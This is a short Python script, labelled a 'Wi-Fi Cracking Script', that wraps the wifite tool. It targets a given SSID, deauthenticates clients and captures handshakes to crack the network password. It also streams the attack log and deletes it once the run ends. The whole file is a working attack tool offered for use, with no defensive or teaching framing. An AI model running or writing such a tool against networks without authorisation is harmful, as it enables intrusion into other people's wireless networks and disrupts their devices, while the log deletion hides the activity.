import subprocess
import threading
import time
import os
import re
import argparse

# Define the fixed keywords to search for in the log file
keywords = ["monitor", "found target", "Found 0 target(s)", "Captured handshake", "saving", "wordlist", "deauth", "Failed", "Access Point Name", "json", "password"]

# Function to remove ANSI escape sequences
def remove_ansi_escape_sequence(text):
    ansi_escape = re.compile(r'\x1B[@-_][0-?]*[@-~]')
    return ansi_escape.sub('', text)

# Function to monitor log file for specific keywords
def monitor_log_file(log_file, keywords):
    with open(log_file, "r") as file:
        while True:
            where = file.tell()
            line = file.readline()
            if not line:
                time.sleep(0.1)
                file.seek(where)
            else:
                cleaned_line = remove_ansi_escape_sequence(line)
                if "deauth" in cleaned_line:
                    print("\r" + cleaned_line + " " * (80 - len(cleaned_line)), end='')
                elif any(keyword in cleaned_line for keyword in keywords if keyword != "deauth"):
                    print("\r" + cleaned_line.strip(), flush=True)

# Function to stop monitor mode using airmon-ng
def stop_monitor_mode(interface):
    try:
        subprocess.run(["sudo", "airmon-ng", "stop", interface], check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        print("Cleanup Process: Monitor mode disabled.")
    except subprocess.CalledProcessError as e:
        print(f"Error stopping monitor mode on {interface}: {e}")

# Function to create the log file if it doesn't exist
def create_log_file(log_file):
    try:
        with open(log_file, 'a'):
            os.utime(log_file, None)
    except FileNotFoundError:
        os.makedirs(os.path.dirname(log_file), exist_ok=True)
        with open(log_file, 'a'):
            os.utime(log_file, None)

# Main function to run the Wi-Fi cracking script and execute additional script
def main():
    # Parse command-line arguments
    parser = argparse.ArgumentParser(description="Wi-Fi Cracking Script")
    parser.add_argument("ssid", help="SSID to crack")
    args = parser.parse_args()

    log_file = "/home/pcso/.local/lib/wifi/crackit.log"

    # Ensure the log file exists or create it
    create_log_file(log_file)

    # SSID to crack
    ssid = args.ssid

    # Construct the Wifite command
    command = ["sudo", "wifite", "-e", ssid, "--no-pmkid"]

    # Start the log file monitoring in separate thread
    monitor_thread = threading.Thread(target=monitor_log_file, args=(log_file, keywords), daemon=True)
    monitor_thread.start()

    with open(log_file, 'w') as log:
        try:
            subprocess.run(command, stdout=log, stderr=subprocess.STDOUT, check=True)
        except subprocess.CalledProcessError as e:
            print(f"An error occurred while cracking password: {e}")

    time.sleep(1)

    # Stop monitor mode as part of cleanup process
    stop_monitor_mode("wlan0mon")  # Replace with your actual interface name

    # Delete the log file after script completion
    if os.path.exists(log_file):
        os.remove(log_file)

if __name__ == "__main__":
    main()
